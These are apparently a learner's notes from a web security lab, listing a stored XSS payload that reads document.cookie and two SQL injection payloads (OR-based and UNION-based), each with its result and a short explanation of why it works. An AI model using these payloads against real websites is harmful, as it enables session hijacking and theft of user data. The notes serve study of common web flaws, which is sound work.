XSS Stored - What I Did
- Payload: <img src=x onerror="alert(document.cookie)">
- Result: Stole session cookie
- Why: Browser executes onerror when img fails

SQLi OR-based - What I Did
- Payload: 1' OR '1'='1
- Result: Dumped all users
- Why: '1'='1' is always true, so OR returns everything

SQLi UNION-based - What I Did
- Payload: 1 UNION SELECT 1,2,3--
- Result: Revealed admin
- Why: UNION combines queries, -- comments out password check
